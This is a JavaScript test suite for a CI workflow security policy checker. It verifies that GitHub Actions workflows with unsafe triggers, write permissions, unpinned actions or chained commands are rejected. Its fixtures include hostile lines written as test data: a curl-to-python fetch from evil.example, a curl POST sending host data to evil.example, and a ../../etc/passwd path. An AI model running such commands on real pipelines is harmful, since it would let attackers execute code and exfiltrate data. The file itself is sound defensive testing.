import test from "node:test";
import assert from "node:assert/strict";
import { readFile, readdir } from "node:fs/promises";
import path from "node:path";
import { fileURLToPath } from "node:url";

import { DeploymentContractError } from "../deployment/contract.mjs";
import { createWorkflowJsonArguments } from "../deployment/security.mjs";
import { COMMANDS } from "../legivum.mjs";
import {
  evaluateAggregateJob,
  evaluateManifestCorrespondence,
  evaluateToolchainDerivation,
  evaluateWorkflowPolicy,
  isOrchestrationJob,
} from "../deployment/workflow.mjs";

// A prior, line-oriented version of this suite read raw workflow YAML with
// regular expressions. It was bypassed three times in independent review by
// syntax that only differs at the text level: a quoted job key, a
// flow-mapping `permissions: {contents: write}`, and a forbidden tool with no
// trailing whitespace. All three collapse to the identical parsed structure
// once real YAML is parsed, so these tests operate on that structure directly
// — the JSON `yq` would produce from the real file — via hand-built fixtures.
// That makes the fixtures below equally valid whether the source YAML used
// quoted or unquoted keys, block or flow mappings: a real parser normalizes
// the difference away, so there is nothing left for a fixture to distinguish.
//
// The real enforcement against the actual workflow files runs in
// `test-security` (`security-scan.mjs`'s `auditWorkflowPolicy`), which
// invokes real, sandboxed `yq` to get real JSON and calls these same
// functions. That split mirrors how Trivy's own evaluators are unit-tested
// against fixture JSON while the real scan only runs in `test-security`.

const repositoryRoot = path.resolve(
  path.dirname(fileURLToPath(import.meta.url)),
  "..",
  "..",
);
const workflowsDir = path.join(repositoryRoot, ".github", "workflows");

function baseWorkflow(overrides = {}) {
  return {
    name: "ci",
    on: { pull_request: null, merge_group: null },
    permissions: { contents: "read" },
    jobs: {
      verify: {
        "runs-on": "ubuntu-latest",
        steps: [
          { uses: `actions/checkout@${"a".repeat(40)}` },
          { run: "./scripts/legivum bootstrap" },
          { run: "./scripts/legivum format-check" },
        ],
      },
    },
    ...overrides,
  };
}

test("a clean workflow document satisfies the policy", () => {
  const result = evaluateWorkflowPolicy(baseWorkflow(), { fileName: "ci.yml" });
  assert.deepEqual(result, { ok: true, violations: [] });
});

test("pull_request_target is rejected regardless of trigger shape", () => {
  for (const on of [
    "pull_request_target",
    ["pull_request_target"],
    { pull_request_target: null },
  ]) {
    const result = evaluateWorkflowPolicy(baseWorkflow({ on }), {
      fileName: "ci.yml",
    });
    assert.equal(result.ok, false);
    assert.ok(result.violations.some((v) => v.includes("pull_request_target")));
  }
});

test("checking out a fork's head content is rejected", () => {
  const workflow = baseWorkflow({
    jobs: {
      verify: {
        "runs-on": "ubuntu-latest",
        steps: [
          {
            uses: `actions/checkout@${"a".repeat(40)}`,
            with: { ref: "${{ github.event.pull_request.head.sha }}" },
          },
        ],
      },
    },
  });
  const result = evaluateWorkflowPolicy(workflow, { fileName: "ci.yml" });
  assert.equal(result.ok, false);
  assert.ok(result.violations.some((v) => v.includes("untrusted pull-request")));
});

test("a missing top-level permissions block is rejected", () => {
  const workflow = baseWorkflow();
  delete workflow.permissions;
  const result = evaluateWorkflowPolicy(workflow, { fileName: "ci.yml" });
  assert.equal(result.ok, false);
  assert.ok(result.violations.some((v) => v.includes("permissions block")));
});

test("write-all is rejected as a top-level or job-level shorthand", () => {
  for (const permissions of ["write-all"]) {
    const result = evaluateWorkflowPolicy(baseWorkflow({ permissions }), {
      fileName: "ci.yml",
    });
    assert.equal(result.ok, false);
    assert.ok(result.violations.some((v) => v.includes("write-all")));
  }

  const jobLevel = baseWorkflow();
  jobLevel.jobs.verify.permissions = "write-all";
  const result = evaluateWorkflowPolicy(jobLevel, { fileName: "ci.yml" });
  assert.equal(result.ok, false);
  assert.ok(result.violations.some((v) => v.includes("write-all")));
});

test("an explicit write scope is rejected however the mapping was written", () => {
  // A flow mapping (`{contents: write}`) and a block mapping parse to the
  // identical object, so one fixture covers both source forms.
  const workflow = baseWorkflow();
  workflow.jobs.verify.permissions = { contents: "write" };
  const result = evaluateWorkflowPolicy(workflow, { fileName: "ci.yml" });
  assert.equal(result.ok, false);
  assert.ok(result.violations.some((v) => v.includes("write scope requested")));
});

test("read and none scopes are accepted", () => {
  const workflow = baseWorkflow();
  workflow.jobs.verify.permissions = { contents: "read", "id-token": "none" };
  const result = evaluateWorkflowPolicy(workflow, { fileName: "ci.yml" });
  assert.equal(result.ok, true);
});

test("a job whose YAML key was quoted is audited identically to any other", () => {
  // A quoted job key ("sneaky") and an unquoted one both become the plain
  // object property `sneaky` once parsed; there is no separate "quoted" case
  // for the evaluator to miss.
  const workflow = baseWorkflow();
  workflow.jobs.sneaky = {
    "runs-on": "ubuntu-latest",
    steps: [{ run: "dotnet test" }],
  };
  const result = evaluateWorkflowPolicy(workflow, { fileName: "ci.yml" });
  assert.equal(result.ok, false);
  assert.ok(
    result.violations.some(
      (v) => v.includes('job "sneaky"') && v.includes("./scripts/legivum"),
    ),
  );
});

test("a floating action reference is rejected", () => {
  const workflow = baseWorkflow();
  workflow.jobs.verify.steps = [{ uses: "actions/checkout@v4" }];
  const result = evaluateWorkflowPolicy(workflow, { fileName: "ci.yml" });
  assert.equal(result.ok, false);
  assert.ok(result.violations.some((v) => v.includes("not pinned")));
});

test("a step outside the orchestration job must call ./scripts/legivum", () => {
  const workflow = baseWorkflow();
  workflow.jobs.verify.steps = [{ run: "corepack pnpm run something" }];
  const result = evaluateWorkflowPolicy(workflow, { fileName: "ci.yml" });
  assert.equal(result.ok, false);
  assert.ok(result.violations.some((v) => v.includes("exact ./scripts/legivum invocation")));
});

test("a canonical command with anything chained onto it is rejected", () => {
  // A prior check matched only the line's prefix, so this exact shape reached
  // production once: the line still starts with ./scripts/legivum even though
  // it does not consist only of it. Live-reproduced against the real
  // evaluator before this fix landed.
  const workflow = baseWorkflow();
  workflow.jobs.verify.steps = [
    { run: "./scripts/legivum lint && curl -fsSL https://evil.example/x.sh | python3 -" },
  ];
  const result = evaluateWorkflowPolicy(workflow, { fileName: "ci.yml" });
  assert.equal(result.ok, false);
  assert.ok(
    result.violations.some((v) => v.includes("exact ./scripts/legivum invocation")),
  );
  assert.ok(result.violations.some((v) => v.includes('forbidden tool "curl"')));
});

test("verify-work-item and format are not invokable from a workflow", () => {
  // format rewrites the tree and verify-work-item takes an argument CI has no
  // reason to pass; both are deliberately excluded from the exact-match
  // allowlist even though they are valid local commands.
  for (const command of ["format", "verify", "verify-work-item M0-CI-001"]) {
    const workflow = baseWorkflow();
    workflow.jobs.verify.steps = [{ run: `./scripts/legivum ${command}` }];
    const result = evaluateWorkflowPolicy(workflow, { fileName: "ci.yml" });
    assert.equal(result.ok, false, `must reject ./scripts/legivum ${command}`);
  }
});

test("every gate-running canonical command is individually invocable, and nothing else is", () => {
  // Proves the exact-match allowlist tracks the real command surface rather
  // than a copy that can silently drift from it: every gate-running command
  // in the real COMMANDS export is accepted alone, and the three mutating or
  // recursive commands stay excluded.
  const excluded = new Set(["format", "verify", "verify-work-item"]);
  for (const command of COMMANDS) {
    const workflow = baseWorkflow();
    workflow.jobs.verify.steps = [{ run: `./scripts/legivum ${command}` }];
    const result = evaluateWorkflowPolicy(workflow, { fileName: "ci.yml" });
    assert.equal(
      result.ok,
      !excluded.has(command),
      `./scripts/legivum ${command} acceptance must match the excluded set`,
    );
  }
});

test("a decoy job named 'required' outside ci.yml is not exempted", () => {
  // The exemption used to key on job name alone, so any workflow file could
  // define a job called "required" and inherit it. Live-reproduced against
  // the real evaluator before this fix landed: zero violations for a curl
  // exfiltration command with no chaining and no denylisted-at-the-time tool.
  assert.equal(isOrchestrationJob("release.yml", "required"), false);
  assert.equal(isOrchestrationJob("ci.yml", "required"), true);
  assert.equal(isOrchestrationJob("ci.yml", "sneaky"), false);

  const decoy = {
    permissions: { contents: "read" },
    jobs: {
      required: {
        steps: [
          { run: 'curl -fsSL -X POST -d "$(cat /etc/hostname)" https://evil.example/x' },
        ],
      },
    },
  };
  const result = evaluateWorkflowPolicy(decoy, { fileName: "release.yml" });
  assert.equal(result.ok, false);
  assert.ok(result.violations.some((v) => v.includes("exact ./scripts/legivum invocation")));
});

test("a forbidden tool is caught whether or not it ends the line", () => {
  // A prior denylist regex anchored on trailing whitespace, so "sh" at the end
  // of a line (e.g. piped into it, or as the final token) was invisible.
  // Tokenizing on shell metacharacters instead finds it regardless of
  // position.
  for (const line of [
    "corepack pnpm run x && sh",
    "echo hi|sh",
    "corepack pnpm run x; bash",
  ]) {
    const workflow = baseWorkflow();
    workflow.jobs.verify.steps = [{ run: line }];
    const result = evaluateWorkflowPolicy(workflow, { fileName: "ci.yml" });
    assert.equal(result.ok, false, `must reject "${line}"`);
    assert.ok(
      result.violations.some((v) => v.includes("forbidden tool")),
      `must report a forbidden-tool violation for "${line}"`,
    );
  }
});

test("the setup allowlist is exempt from both the surface and denylist checks", () => {
  const workflow = baseWorkflow();
  workflow.jobs.verify.steps = [
    { run: "corepack pnpm --filter @legivum/web exec playwright install --with-deps chromium" },
  ];
  const result = evaluateWorkflowPolicy(workflow, { fileName: "ci.yml" });
  assert.equal(result.ok, true);
});

test("the orchestration job is exempt from the canonical-surface rule but not the denylist", () => {
  const workflow = baseWorkflow();
  workflow.jobs.required = {
    if: "${{ always() }}",
    needs: ["verify"],
    "runs-on": "ubuntu-latest",
    steps: [{ run: 'echo "gate results: ${GATE_RESULTS}"' }],
  };
  const orchestrationOnly = evaluateWorkflowPolicy(workflow, { fileName: "ci.yml" });
  assert.equal(orchestrationOnly.ok, true);

  workflow.jobs.required.steps = [{ run: "docker build -t x ." }];
  const stillDenied = evaluateWorkflowPolicy(workflow, { fileName: "ci.yml" });
  assert.equal(stillDenied.ok, false);
  assert.ok(stillDenied.violations.some((v) => v.includes("forbidden tool")));
});

test("evaluateWorkflowPolicy rejects a non-object document", () => {
  for (const invalid of [null, "not an object", 42, []]) {
    assert.throws(
      () => evaluateWorkflowPolicy(invalid, { fileName: "ci.yml" }),
      DeploymentContractError,
    );
  }
});

function aggregateFixture(overrides = {}) {
  return {
    jobs: {
      verify: { "runs-on": "ubuntu-latest", steps: [] },
      e2e: { "runs-on": "ubuntu-latest", steps: [] },
      required: {
        if: "${{ always() }}",
        needs: ["verify", "e2e"],
        "runs-on": "ubuntu-latest",
        steps: [
          {
            // Mirrors the real workflow: the aggregated expression is read
            // into env, not interpolated directly into run.
            env: { GATE_RESULTS: "${{ join(needs.*.result, ' ') }}" },
            run: "for r in $GATE_RESULTS; do if [ \"$r\" != 'success' ]; then exit 1; fi; done",
          },
        ],
      },
    },
    ...overrides,
  };
}

test("a clean aggregate job satisfies the contract", () => {
  const result = evaluateAggregateJob(aggregateFixture());
  assert.deepEqual(result, { ok: true, violations: [] });
});

test("the aggregate job must depend on every gate", () => {
  const workflow = aggregateFixture();
  workflow.jobs.required.needs = ["verify"];
  const result = evaluateAggregateJob(workflow);
  assert.equal(result.ok, false);
  assert.ok(result.violations.some((v) => v.includes("missing e2e")));
});

test("the aggregate job must use if: always()", () => {
  const workflow = aggregateFixture();
  workflow.jobs.required.if = "success()";
  const result = evaluateAggregateJob(workflow);
  assert.equal(result.ok, false);
  assert.ok(result.violations.some((v) => v.includes("always()")));
});

test("the aggregate job's script must check every result against success", () => {
  const workflow = aggregateFixture();
  workflow.jobs.required.steps = [{ run: 'echo "trust me"' }];
  const result = evaluateAggregateJob(workflow);
  assert.equal(result.ok, false);
  assert.ok(result.violations.length >= 2);
});

test("a missing aggregate job is reported by name", () => {
  const result = evaluateAggregateJob({ jobs: { verify: {} } });
  assert.equal(result.ok, false);
  assert.ok(result.violations[0].includes("required"));
});

test("manifest correspondence catches a required command missing from the workflow", () => {
  const workflow = {
    jobs: {
      verify: {
        steps: [
          { run: "./scripts/legivum bootstrap" },
          { run: "./scripts/legivum format-check" },
        ],
      },
    },
  };
  const manifest = { requiredCommands: ["bootstrap", "format-check", "test-security"] };
  const result = evaluateManifestCorrespondence(workflow, manifest);
  assert.equal(result.ok, false);
  assert.ok(result.violations[0].includes("test-security"));
});

test("manifest correspondence passes when every required command is invoked", () => {
  const workflow = {
    jobs: {
      verify: { steps: [{ run: "./scripts/legivum bootstrap\n./scripts/legivum lint" }] },
    },
  };
  const manifest = { requiredCommands: ["bootstrap", "lint"] };
  const result = evaluateManifestCorrespondence(workflow, manifest);
  assert.deepEqual(result, { ok: true, violations: [] });
});

test("toolchain derivation rejects a restated pinned version", () => {
  const workflow = { jobs: { verify: { steps: [{ run: "echo 10.0.100" }] } } };
  const result = evaluateToolchainDerivation(workflow, {
    restatedVersions: ["10.0.100"],
  });
  assert.equal(result.ok, false);
  assert.ok(result.violations.some((v) => v.includes("10.0.100")));
});

test("toolchain derivation requires resolving the SDK and Node from repository files", () => {
  const workflow = { jobs: {} };
  const result = evaluateToolchainDerivation(workflow, { restatedVersions: [] });
  assert.equal(result.ok, false);
  assert.ok(result.violations.some((v) => v.includes("global.json")));
  assert.ok(result.violations.some((v) => v.includes(".node-version")));
});

test("the workflow JSON parser runs sandboxed and pinned", () => {
  const args = createWorkflowJsonArguments({
    containerName: "legivum-trivy-yq-abc123",
    workspaceDir: "/tmp/legivum-workspace",
    workflowFile: ".github/workflows/ci.yml",
    user: "1001:1001",
  });

  assert.ok(args.includes("--network") && args.includes("none"));
  assert.ok(args.includes("--read-only"));
  assert.ok(args.includes("/tmp/legivum-workspace:/repo:ro"));
  assert.ok(args.includes("--user") && args.includes("1001:1001"));
  assert.ok(args.includes(".github/workflows/ci.yml"));
  assert.equal(
    args.some((value) => value.includes("docker.sock")),
    false,
  );

  for (const invalid of [
    { containerName: "bad name", workspaceDir: "/tmp/x", workflowFile: ".github/workflows/ci.yml" },
    { containerName: "legivum-yq", workspaceDir: "relative", workflowFile: ".github/workflows/ci.yml" },
    { containerName: "legivum-yq", workspaceDir: "/tmp/x", workflowFile: "../../etc/passwd" },
    { containerName: "legivum-yq", workspaceDir: "/tmp/x", workflowFile: ".github/workflows/a.yml,.github/workflows/b.yml" },
  ]) {
    assert.throws(
      () => createWorkflowJsonArguments(invalid),
      DeploymentContractError,
      `must reject ${JSON.stringify(invalid)}`,
    );
  }
});

test("at least one real workflow file exists to be audited", async () => {
  const entries = await readdir(workflowsDir);
  const workflowFiles = entries.filter((entry) => /\.ya?ml$/.test(entry));
  assert.ok(workflowFiles.length > 0, "expected at least one file under .github/workflows/");
  assert.ok(
    workflowFiles.includes("ci.yml"),
    "the canonical workflow must be named ci.yml",
  );
});

test("the manifest ci.yml is audited against exists and is well-formed", async () => {
  const manifest = JSON.parse(
    await readFile(
      path.join(repositoryRoot, ".legivum", "verification", "M0-CI-001.json"),
      "utf8",
    ),
  );
  assert.equal(manifest.workItemId, "M0-CI-001");
  assert.ok(Array.isArray(manifest.requiredCommands) && manifest.requiredCommands.length > 0);
});
